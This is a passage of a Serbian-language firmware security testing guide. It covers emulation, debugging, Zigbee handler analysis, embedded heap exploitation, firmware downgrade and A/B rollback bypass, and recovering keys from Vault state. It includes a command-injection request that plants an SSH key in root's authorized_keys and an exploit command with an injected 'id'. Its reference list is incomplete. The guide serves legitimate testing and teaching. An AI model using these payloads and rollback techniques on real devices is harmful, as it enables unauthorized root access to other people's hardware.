- Kad god je moguće, dajte prednost emulaciji ili statičkoj analizi za pribavljanje tajni, bez menjanja ciljnog hardvera.


Emulacija firmvera omogućava **dinamičku analizu** rada uređaja ili pojedinačnog programa. Ovaj pristup može naići na izazove zbog zavisnosti od hardvera ili arhitekture, ali prebacivanje korenskog sistema datoteka ili određenih binarnih datoteka na uređaj odgovarajuće arhitekture i redosleda bajtova, kao što je Raspberry Pi, ili na unapred pripremljenu virtuelnu mašinu, može olakšati dalje testiranje.

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>Emulacija pojedinačnih binarnih datoteka

Pri ispitivanju pojedinačnih programa ključno je utvrditi njihov redosled bajtova i arhitekturu procesora.

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>Primer sa arhitekturom MIPS

Za emulaciju binarne datoteke za arhitekturu MIPS može se koristiti komanda:

```bash
file ./squashfs-root/bin/busybox
```

A za instaliranje neophodnih alata za emulaciju:

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

Za MIPS (redosled bajtova od najznačajnijeg ka najmanje značajnom) koristi se `qemu-mips`, a za binarne datoteke s obrnutim redosledom bajtova koristi se `qemu-mipsel`.

#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>Emulacija ARM arhitekture

Postupak za ARM binarne datoteke je sličan: za emulaciju se koristi emulator `qemu-arm`.

### <span class="translation-source-anchor" id="full-system-emulation"></span>Emulacija celog sistema

Alati kao što su [Firmadyne](https://github.com/firmadyne/firmadyne), [Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit) i drugi olakšavaju emulaciju celog firmvera, automatizuju proces i pomažu u dinamičkoj analizi.

### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>Rekonstrukcija podeljenih i verifikovanih korenskih sistema datoteka za emulaciju

Ako je superblok SquashFS-a čitljiv, ali su pomeraji inoda, direktorijuma ili tabele fragmenata nemogući, nemojte odmah da zakrpite `unsquashfs`. Obrnuto analizirajte binarnu datoteku ranog pokretanja i reprodukujte graf blokovnih uređaja koji ona stvara: ugrađeni sistemi mogu da izlože nominalnu korensku particiju, ali da stvarni sistem datoteka sastave pomoću mapiranja `dm-linear`, koje dodaje sektore pozajmljene iz druge particije. Provere samo superbloka mogu uspeti čak i kada su svi kasniji blokovi metapodataka pomereni.<sup>[[11]](#references)</sup>

Tačno očuvajte aritmetiku firmvera. Konkretno, utvrdite da li su dužine izražene u bajtovima, sektorima od 512 bajtova ili stranicama od 4 KiB; reprodukujte pomeranja i odsecanje istim redosledom i uzmite u obzir završne regione koji zavise od banke u A/B rasporedima. Na primer, `(partition_bytes >> 12) << 3` prvo se odseca na granicu od 4 KiB, a tek zatim se rezultat izražava u sektorima od 512 bajtova; zamena izrazom `partition_bytes // 512` može pomeriti dodati opseg za nekoliko kilobajta i oštetiti sve naredne SquashFS tabele.<sup>[[11]](#references)</sup>

Korisni postupak provere je:<sup>[[11]](#references)</sup>

1. Iz binarnog fajla verifikatora/init procesa utvrdite izvorni uređaj, početni sektor i dužinu svakog segmenta `dm-linear`.
2. Spojite ili mapirajte opsege bez menjanja semantike njihovog poravnanja.
3. Ako izdvajanje i dalje ne uspeva, pretražite samo mali prozor oko predviđene granice i zahtevajte nekoliko uzastopnih ispravnih metapodatkovnih struktura, umesto da prihvatite samo naizgled uverljiv superblok.
4. Pokrenite neizmenjeni `unsquashfs` nad rekonstruisanom slikom; uspešan obilazak svih direktorijuma i fragmenata jači je dokaz od `unsquashfs -stat`.

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>Zamena dm-verity-ja pod kontrolom analitičara

Kada analitičar kontroliše QEMU jezgro, initramfs i virtuelne diskove, izmenjeni koren može da se pokrene zamenom proizvođačevog PID 1 procesa za verifikaciju malim statički povezanim init procesom. Ovo je **zamena lanca pokretanja u laboratoriji**, a ne zaobilaženje dm-verity-ja, njegovog RSA potpisa, Secure Boot-a ili ključa zapečaćenog u TPM-u.<sup>[[11]](#references)</sup>

Zamenski init treba da oponaša operativne delove prvobitnog postupka pokretanja: montira `devtmpfs`, pozove `setsid()`, poveže `/dev/console` sa deskriptorima datoteka 0–2, montira `/proc` i `/sys` i sačeka dostavljeni blok-uređaj, montira izmenjeni koren samo za čitanje, odvaja pseudo-sisteme datoteka starog korena, premešta novo montiranje na `/`, poziva `chroot` i pomoću `execve()` pokreće originalni `/sbin/init` iz firmvera. Odvajanje uređaja `/dev`, `/proc` i `/sys` **pre** poziva `MS_MOVE` sprečava slučajno odvajanje tačaka montiranja koje pripadaju novom korenu.<sup>[[11]](#references)</sup>

Promenljivo stanje uređaja držite odvojeno od izmenjenog nepromenljivog korena. qcow2 preklopni sloj može da sačuva LVM stanje originalnog diska, dok drugi virtio disk, montiran samo za čitanje, pruža izmenjeni SquashFS:<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>Otklanjanje grešaka u stanju slike van mreže

Pregledajte trajno stanje izvan gosta kada sporo pokretanje, destruktivne skripte pri pokretanju ili nepouzdano zapisivanje konzole otežavaju utvrđivanje uzroka greške. Nikada ne priključujte preklopni sloj koji koristi pokrenuta virtuelna mašina; izložite ga pomoću `qemu-nbd`, ograničite LVM otkrivanje na željenu NBD particiju i deaktivirajte grupu volumena pre prekida veze.<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

Za ponovljivo izolovanje grešaka upisujte datoteke sa vremenskim oznakama na stabilan, upisiv volumen i proverite ih van mreže; `/dev/kmsg`, FIFO kanali i privremene konzole mogu dati lažno negativne rezultate zbog ograničavanja učestalosti ili ranog gašenja procesa. Takođe uporedite tačne interfejse između slojeva pre menjanja nepovezanog koda: `uname -r` naspram `/lib/modules/`, mogućnosti ext4 sistema datoteka na disku naspram konfiguracije jezgra, kao i generaciju Mesa `libGL` naspram ABI-ja DRI upravljačkog programa i naziva upravljačkih programa izvedenih iz PCI podataka. Komponenta može da postoji, pa čak i da se uspešno učita pomoću `dlopen()`, a da pritom ostane neupotrebljiva zato što njen potrošač očekuje drugačiji ABI.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>Dinamička analiza u praksi

U ovoj fazi se za analizu koristi stvarno ili emulirano okruženje uređaja. Neophodno je zadržati pristup operativnom sistemu i sistemu datoteka preko ljuske. Emulacija možda neće savršeno oponašati interakcije sa hardverom, pa će povremeno biti potrebno ponovo pokrenuti emulaciju. Analiza treba ponovo da obuhvati sistem datoteka, da ispita izložene veb-stranice i mrežne servise i da istraži ranjivosti pokretačkog programa. Testovi integriteta firmvera ključni su za otkrivanje mogućih ranjivosti usled skrivenih pristupnih mehanizama.

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>Tehnike analize tokom izvršavanja

Analiza tokom izvršavanja podrazumeva interakciju sa procesom ili binarnom datotekom u njenom radnom okruženju, uz upotrebu alata kao što su gdb-multiarch, Frida i Ghidra za postavljanje tačaka prekida i otkrivanje ranjivosti pomoću fazinga i drugih tehnika.

Za ugrađene ciljne sisteme bez potpunog programa za otklanjanje grešaka, **kopirajte na uređaj statički povezani `gdbserver`** i povežite se sa njim na daljinu:<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Mapiranje poruka Zigbee/radio koprocesora

U IoT čvorištima, RF stek je često podeljen između **radio MCU-a** i Linux procesa u korisničkom prostoru. Koristan postupak je da se mapira putanja:<sup>[[8]](#references)</sup>

1. **RF okvir** koji se prenosi bežično
2. **parser na strani kontrolera** u radio MCU-u
3. **tekstualni protokol preko serijske veze/UART-a ili TLV protokol** prosleđen Linuxu (na primer `/dev/tty*`)
4. **dispečer aplikacije** u glavnom demonu
5. **rukovalac specifičan za protokol / mašina stanja**

Ova arhitektura stvara dva cilja za reverzni inženjering umesto jednog. Ako kontroler pretvara binarne radio-okvire u tekstualni protokol kao što je `Group,Command,arg1,arg2,...`, utvrdite:

- **grupe poruka** i tabele za dispečiranje
- Koje poruke mogu stići sa **mreže** , a koje potiču od samog kontrolera
- Tačna **polja za razlikovanje specifična za proizvođača** (na primer Zigbee `manufacturer_code` i prilagođeni `cluster_command`)
- Koji rukovaoci su dostupni samo tokom faza **puštanja u rad**, otkrivanja ili preuzimanja firmvera/modela

Za Zigbee konkretno, snimite saobraćaj u toku uparivanja i proverite da li se cilj i dalje oslanja na podrazumevani **Link Key** `ZigBeeAlliance09`. Ako je tako, prisluškivanje saobraćaja tokom puštanja u rad može otkriti **Network Key**. Instalacioni kodovi u Zigbee 3.0 smanjuju ovu izloženost, zato zabeležite da li ih testirani uređaj zaista zahteva.

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>Rukovaoci protokolima specifičnim za proizvođača i dostupnost ograničena FSM-om

Komande Zigbee/ZCL specifične za proizvođača često su bolja meta od standardizovanih klastera, jer vode do **prilagođenog koda za parsiranje** i internih **FSM-ova** sa slabije proverenom validacijom.<sup>[[8]](#references)</sup>

Практични ток рада:

- Obrnuto analizirajte dispečer komandi dok ne pronađete **rukovalac dostupan samo proizvođaču**.
- Utvrdite tabele za **stanje FSM-a**, **događaj**, **proveru**, **akciju** i **sledeće stanje** .
- Identifikujte **prelazna stanja** koja automatski prelaze u sledeće stanje i grane za ponovni pokušaj/grešku koje na kraju resetuju ili oslobađaju stanje pod kontrolom napadača.
- Potvrdite koje su legitimne razmene protokola neophodne da bi se demon doveo u ranjivo stanje, umesto da pretpostavite da je do neispravnog rukovaoca uvek moguće doći.

Kod protokola osetljivih na vremensko usklađivanje, reprodukcija paketa iz Python okvira može biti prespora. Pouzdaniji pristup je da se na stvarnom hardveru emulira legitiman uređaj (na primer, **nRF52840**) pomoću steka proizvođačkog kvaliteta, kako bi se izložile odgovarajuće **krajnje tačke**, **atributi** i vremensko usklađivanje tokom puštanja u rad.

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>Klasa grešaka u ugrađenim demonima povezana s fragmentiranim preuzimanjima

Ponavljajuća klasa grešaka u firmveru javlja se pri **fragmentiranim preuzimanjima binarnih objekata/modela/konfiguracije**:<sup>[[8]](#references)</sup>

1. **Prvi fragment** (`offset == 0`) čuva `ctx->total_size` i alocira `malloc(total_size)`.
2. Naredni fragmenti proveravaju samo **lokalna za paket** polja pod kontrolom napadača, kao što je `packet_total_size >= offset + chunk_len`.
3. Kopiranje koristi `memcpy(&ctx->buffer[offset], chunk, chunk_len)` bez provere u odnosu na **prvobitnu veličinu alociranog bafera**.

To omogućava napadaču da pošalje:

- Prvi ispravan fragment s navedenom **malom** ukupnom veličinom, čime se nameće mala alokacija na hipu.
- Kasniji fragment s **očekivanim pomakom** , ali većim `chunk_len`.
- Falsifikovanu veličinu lokalnu za paket koja zadovoljava nove provere, a ipak uzrokuje prekoračenje prvobitno alociranog bafera.

Kada se ranjiva putanja nalazi iza logike puštanja u rad, eksploatacija mora da obuhvati dovoljno **emulacije uređaja** da se cilj dovede u očekivano stanje preuzimanja modela ili binarnog objekta pre slanja neispravnih fragmenata.

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>Okidači `free()` pokrenuti protokolom

U ugrađenim demonima najlakši način za pokretanje eksploatacije metapodataka hipa često nije „čekanje na čišćenje“, već **izazivanje sopstvenog rukovanja greškama u protokolu**:<sup>[[8]](#references)</sup>

- Pošaljite neispravne naredne fragmente da biste FSM doveli u stanje **ponovnog pokušaja** ili **greške** .
- Prekoračite prag broja ponovnih pokušaja kako bi demon **resetovao kontekst** i oslobodio oštećeni bafer.
- Iskoristite ovo predvidljivo pozivanje funkcije `free()` da biste pokrenuli primitive alokatora pre nego što se proces sruši iz nepovezanih razloga.

Ovo je naročito korisno protiv alokatora tipa **musl/uClibc/dlmalloc** u ugrađenom Linuxu, gde oštećivanje metapodataka bloka može da pretvori logiku unlink/unbin u primitivu za upis. Stabilan obrazac je da se ošteti **polje veličine** kako bi se prolazak alokatora preusmerio na **lažne blokove postavljene unutar bafera u kojem je došlo do prekoračenja**, umesto da se odmah pregaze stvarni pokazivači u binovima i sruši proces.

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>Eksploatacija binarnih datoteka i dokaz koncepta

Izrada PoC-a za otkrivene ranjivosti zahteva duboko razumevanje arhitekture ciljnog sistema i programiranja u jezicima nižeg nivoa. Zaštite tokom izvršavanja binarnih datoteka retke su u ugrađenim sistemima, ali kada postoje, mogu biti neophodne tehnike kao što je programiranje orijentisano na povratak (ROP).

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>Beleške o eksploataciji fastbin-a u uClibc-u (ugrađeni Linux)

- **Fastbin-i i konsolidacija:** uClibc koristi fastbin-e slično kao glibc. Kasnija velika alokacija može da pokrene `__malloc_consolidate()`, pa svaki lažni blok mora da prođe provere (razumna veličina, `fd = 0` i okolni blokovi koji se smatraju „zauzetim“).<sup>[[6]](#references)</sup>
- **Бинарни фајлови који нису PIE под ASLR-ом:** ако је ASLR омогућен, али главни бинарни фајл **није PIE**, адресе унутар бинарног фајла `.data/.bss` остају стабилне. Можете циљати област која већ личи на исправно заглавље heap блока како бисте усмерили fastbin алокацију на **табелу показивача на функције**.
- **NUL који зауставља парсирање:** приликом парсирања JSON-а, `\x00` у корисном садржају може да заустави парсирање, а да притом задржи завршне бајтове под контролом нападача за преусмеравање стека/ROP ланац.
- **Shellcode преко `/proc/self/mem`:** ROP ланац који позива `open("/proc/self/mem")`, `lseek()` и `write()` може да постави извршиви shellcode у познато мапирање меморије и скочи на њега.

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>Припремљени оперативни системи за анализу фирмвера

Оперативни системи као што су [AttifyOS](https://github.com/adi0x90/attifyos) и [EmbedOS](https://github.com/scriptingxss/EmbedOS) пружају унапред конфигурисана окружења за безбедносно тестирање фирмвера, опремљена неопходним алатима.

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>Припремљени оперативни системи за анализу фирмвера

- [**AttifyOS**](https://github.com/adi0x90/attifyos): AttifyOS је дистрибуција намењена да вам помогне у безбедносној процени и тестирању пенетрације уређаја Интернета ствари (IoT). Штеди вам много времена тако што нуди унапред конфигурисано окружење са свим потребним алатима.
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS): оперативни систем за тестирање безбедности уграђених система, заснован на Ubuntu 18.04 и унапред опремљен алатима за безбедносно тестирање фирмвера.

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>Напади враћањем на старију верзију фирмвера и небезбедни механизми ажурирања

Чак и када произвођач проверава криптографски потпис слика фирмвера, **заштита од враћања на старију верзију (downgrade) често изостаје**. Када покретачки програм или програм за опоравак проверава само потпис помоћу уграђеног јавног кључа, али не упоређује *верзију* (или монотонски бројач) слике која се уписује, нападач може легитимно да инсталира **старији, рањиви фирмвер који и даље има важећи потпис** и тако поново уведе рањивости које су биле отклоњене.<sup>[[4]](#references)</sup>

Типичан ток напада:

1. **Набавите старију потписану слику**
   * Преузмите је са јавног портала за преузимање произвођача, CDN-а или сајта за подршку.
   * Извуците је из пратећих мобилних или десктоп апликација (нпр. из директоријума `assets/firmware/` унутар Android APK-а).
   * Преузмите је из репозиторијума трећих страна, као што су VirusTotal, интернет архиве, форуми итд.
2. **Отпремите слику на уређај или му је учините доступном** преко било ког изложеног канала за ажурирање:
   * веб-интерфејс, API мобилне апликације, USB, TFTP, MQTT итд.
   * Многи потрошачки IoT уређаји излажу HTTP(S) крајње тачке *без аутентификације* које прихватају Base64-кодиране бинарне датотеке фирмвера, декодирају их на серверу и покрећу опоравак или надоградњу.
3. Након враћања на старију верзију, искористите рањивост која је отклоњена у новијем издању (на пример, филтер за спречавање убацивања команди који је додат касније).
4. По жељи поново упишите најновију слику или онемогућите ажурирања како бисте избегли откривање након успостављања трајног приступа.

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>Пример: убацивање команди након враћања на старију верзију

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

У рањивом фирмверу (враћеном на старију верзију), параметар `md5` се директно надовезује на shell команду без санитизације, што омогућава убацивање произвољних команди (овде — омогућавање root приступа путем SSH кључа). Касније верзије фирмвера увеле су основни филтер знакова, али због непостојања заштите од враћања на старију верзију исправка не решава проблем.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>Извлачење фирмвера из мобилних апликација

Многи произвођачи у своје пратеће мобилне апликације укључују целокупне слике фирмвера како би апликација могла да ажурира уређај преко Bluetooth-а/Wi-Fi-ја. Ови пакети се обично чувају нешифровано у APK/APEX датотеци, на путањама као што су `assets/fw/` или `res/raw/`. Алатке као што су `apktool`, `ghidra` или чак обичан `unzip` омогућавају вам да извучете потписане слике без физичког приступа хардверу.<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>Заобилажење заштите од враћања на старију верзију само у програму за ажурирање код дизајна са A/B слотовима

Неки произвођачи ипак примењују **механизам за спречавање враћања**, али само у логици *програма за ажурирање* (на пример, у UDS рутини преко CAN-а, команди за опоравак или OTA агента у корисничком простору). Ако **покретачки програм** касније проверава само потпис/CRC слике и верује табели партиција или метаподацима слота, заштиту од враћања на старију верзију и даље је могуће заобићи.<sup>[[7]](#references)</sup>

Типичан слаб дизајн:

- Метаподаци фирмвера садрже и опис верзије и **безбедносни бројач за спречавање враћања** / монотони бројач.
- Програм за ажурирање упоређује бројач слике са вредношћу сачуваном у трајној меморији и одбија старије потписане слике.
- Покретачки програм **не** обрађује тај бројач и пре покретања изабраног слота проверава само заглавље, CRC и потпис.
- Активирање слота чува се засебно, у табели партиција или бројачу генерација за сваки слот, и **није криптографски везано** за тачан хеш фирмвера који је проверен.

То у системима са два слота омогућава **примитив за проверу једне слике и покретање друге** . Ако нападач може да наведе програм за ажурирање да означи слот B као следећу мету покретања користећи актуелну потписану слику, а затим препише слот B пре поновног покретања, покретачки програм и даље може покренути фирмвер са старијом верзијом јер верује само већ потврђеним метаподацима слота.

Уобичајени образац злоупотребе:

1. Отпремите **актуелни потписани** фирмвер у пасивни слот и покрените уобичајену рутину провере/пребацивања како би распоред означио тај слот као следећи активни.
2. **Још не покрећите систем поново**. У истој сесији поново покрените рутину припреме/брисања слота.
3. Искористите застарело стање покретања или логику застарелог избора слота да би програм за ажурирање обрисао **исти физички слот** који је управо постављен као активан.
4. Упишите у тај слот **старији, али и даље потписан** фирмвер.
5. Прескочите рутину провере која спроводи ограничење враћања и директно поново покрените систем.
6. Покретачки програм бира активирани слот, проверава само потпис/интегритет и покреће стари фирмвер.

На шта треба обратити пажњу при анализи имплементација A/B ажурирања:

- Избор слота се заснива на **заставицама за време покретања** које се не освежавају након успешног пребацивања.
- Rutina nalik `prepare_passive_slot()` koja briše slot na osnovu zastarelog stanja umesto **trenutnog potvrđenog rasporeda**.
- Funkcija nalik `part_write_layout()` koja samo uvećava **brojač generacije** / aktivnu oznaku i ne čuva provereni heš slike.
- Provere zaštite od vraćanja na stariju verziju implementirane u korisničkom prostoru ili kodu programa za ažuriranje, ali **ne** u ROM-u / pokretačkom programu / fazama bezbednog pokretanja.
- Rutine za brisanje ili oporavak koje ostavljaju slot označenim kao mogućim za pokretanje čak i nakon što je njegov sadržaj uklonjen i ponovo upisan.

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>Kontrolna lista za procenu logike ažuriranja

* Da li su prenos/autentifikacija *krajnje tačke za ažuriranje* adekvatno zaštićeni (TLS + autentifikacija)?
* Da li uređaj proverava **brojeve verzija** ili **monotoni brojač za sprečavanje vraćanja na stariju verziju** pre flešovanja?
* Da li se slika proverava u okviru lanca bezbednog pokretanja (npr. ROM kod proverava potpise)?
* Da li **pokretački program sprovodi istu zaštitu od vraćanja na stariju verziju** kao program za ažuriranje, umesto da proverava samo potpis/CRC?
* Da li su metapodaci za aktivaciju slota **vezani za provereni sažetak/verziju firmvera** ili se slot može izmeniti nakon što je promovisan?
* Nakon uspešnog prebacivanja slota, da li se uređaj obavezno ponovo pokreće ili su rutine za kasnije ažuriranje/brisanje i dalje dostupne u istoj sesiji?
* Da li kod korisničkog prostora sprovodi dodatne provere ispravnosti (npr. dozvoljenu mapu particija, broj modela)?
* Da li tokovi ažuriranja koji su *delimični* ili koriste *rezervnu kopiju* ponovo koriste istu logiku provere?

> 💡  Ako bilo šta od navedenog nedostaje, platforma je verovatno ranjiva na napade vraćanja na stariju verziju.

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>Ranjivi firmver za vežbu

Da biste vežbali otkrivanje ranjivosti u firmveru, za početak koristite sledeće projekte ranjivog firmvera.

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- Projekat Damn Vulnerable Router Firmware
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Prokleto ranjivi ARM ruter (DVAR)
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Azeria laboratorijska virtuelna mašina 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Prokleto ranjiv IoT uređaj (DVID)
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>Uporedite ranjivu IoT sliku sa njenim ispravljenim parnjakom

[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench) pruža sintetičke Yocto `qemuarm64` slike sa jednim profilom uređaja i jednom slabošću po slici, kao i ispravljene parnjake za poređenje.<sup>[[16]](#references)</sup> Ovo su laboratorijske slike, **ne firmver proizvođača**: neki slučajevi izvedeni iz radio-komunikacije prenose aplikacione okvire preko MQTT-a ili TCP-a, umesto da emuliraju radio-komunikaciju.<sup>[[17]](#references)</sup> Pokrećite ih samo u izolovanom okruženju namenjenom za jednokratnu upotrebu; ne izlažite prosleđene portove nepouzdanim mrežama.<sup>[[16]](#references)</sup>

Da biste regresiono testirali eksploat, napravite jednu sliku i njenu bliznakinju `-fixed`, pa ih pokrenite **jednu po jednu**, i pošaljite isti ulaz svakoj.<sup>[[17]](#references)[[18]](#references)</sup> Fiksirana bliznakinja zadržava uređaj i servis, ali uklanja ciljanu slabost.<sup>[[18]](#references)</sup> `--only-fixed` bira samo ispravljene slike, a `--firmware` ograničava izradu na tačan ID.<sup>[[19]](#references)</sup> Docker Compose pravi Yocto sliku; za pokretanje na hostu potrebni su QEMU i `zstd`, ili `scripts/run-qemu-docker.sh` na Linux Docker hostu.<sup>[[16]](#references)</sup>

Na primer, iz korena repozitorijuma za benčmark uporedite slučaj [ubrizgavanja komande](../../pentesting-web/command-injection.md) u MQTT održavanje pametne utičnice.<sup>[[17]](#references)</sup> Pokrenite ranjivu sliku u jednom terminalu, zatim pokrenite klijenta u drugom; zaustavite QEMU pre pokretanja fiksirane slike i ponovite isti zahtev klijenta.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Klijent koristi MQTT port `1883`, prosleđen sa hosta; odgovor ranjive slike sadrži `uid=0(root)`, dok fiksirana slika ne bi trebalo da izvrši ubačeni `id`.<sup>[[17]](#references)[[18]](#references)</sup> Ovim se proverava signal eksploata, a ne samo statički nalaz.

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

Za druge ID-jeve slika i klijente za testiranje specifične za protokol, pogledajte vodič za korisne podatke uređaja u benčmarku. Njegov sintetički slučaj PLC-a prosleđuje Modbus/TCP `502` iz gosta na port `1502` hosta; stranice za [Modbus](../../network-services-pentesting/pentesting-modbus.md) i [MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md) obrađuju osnovne protokole.<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>Vraćanje ključeva za dešifrovanje firmvera iz stanja ugrađenog KMS/Vault sistema

Kada slika ažuriranja kombinuje male metapodatke u otvorenom tekstu sa velikim blobom visoke entropije, najpre analizirajte kontejner, pre nego što pokušate bilo kakvu grubu silu:<sup>[[1]](#references)</sup>

- Izbacite zaglavlja, ofsete i granice linija pomoću `hexdump`, `xxd`, `strings -tx`, `base64 -d` i `binwalk -E`.
- `Salted__` obično označava OpenSSL format `enc`: narednih 8 bajtova čini so, a preostali bajtovi šifrat.
- Base64 polje koje se dekodira u tačno `256` bajtova snažan je nagoveštaj da gledate RSA-2048 šifrat kojim je zaštićena nasumično generisana lozinka/ključ sesije firmvera.
- Odvojeni PGP materijal u istoj datoteci često štiti samo autentičnost; nemojte pretpostavljati da služi za poverljivost.

Ako potraga za statičkim ključevima (`grep`, `strings`, pretrage za PEM/PGP) ne uspe, obrnuto analizirajte **operativni put dešifrovanja** , umesto da samo tražite privatne ključeve:

- Dekompajlirajte program za ažuriranje/upravljanje i pratite ko čita šifrovani blob, koja pomoćna funkcija/API ga razmotava i koji logički naziv ključa traži.
- Pretražite izdvojeni osnovni sistem datoteka u potrazi za stanjem KMS-a (`vault/`, `transit/`, `pkcs11`, `keystore`, `sealed-secrets`), kao i datotekama jedinica i skriptama za pokretanje.
- Tretirajte nezaštićeni tekst `vault operator unseal ...`, ključeve za oporavak, tokene za početno podešavanje ili lokalne skripte za automatsko otpečaćivanje KMS-a kao ekvivalent materijala privatnog ključa.

Ako se uz uređaj isporučuju originalni Vault program i pozadinski sistem za skladištenje, obično je lakše ponovo pokrenuti to okruženje nego iznova implementirati interne mehanizme Vault-a:

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

Kada imate root pristup kloniranom KMS-u:

- Omogućite izvoz transit ključeva samo unutar izolovanog klona: `vault write transit/keys/<name>/config exportable=true`
- Izvezite ključ za razmotavanje: `vault read transit/export/encryption-key/<name>`
- Isprobajte oporavljeni RSA ključ koristeći tačan par dopuna/heš koji koristi KMS. Neuspešno dešifrovanje PKCS#1 v1.5 i neuspešno podrazumevano OAEP dešifrovanje **ne** dokazuju da je ključ pogrešan; mnogi tokovi zasnovani na Vault-u koriste OAEP sa SHA-256, dok se uobičajene biblioteke podrazumevano služe SHA-1.
- Ako sadržaj počinje sa `Salted__`, tačno ponovite KDF za OpenSSL koji koristi proizvođač (`EVP_BytesToKey`, često MD5 na starijim uređajima) pre pokušaja dešifrovanja AES-CBC-om.

Time „šifrovani firmver” postaje opštiji problem: **oporavite operativne ključeve na strani uređaja, a zatim van mreže ponovite tačne parametre razmotavanja i KDF-a**.

## <span class="translation-source-anchor" id="training-and-certifications"></span>Obuke i sertifikati

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Razbijanje zaštite firmvera uz Claude: veština na nivou seniora, autonomija na nivou juniora](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [Metodologija testiranja bezbednosti firmvera](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [Praktično hakovanje IoT uređaja: merodavan vodič za napade na internet stvari](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
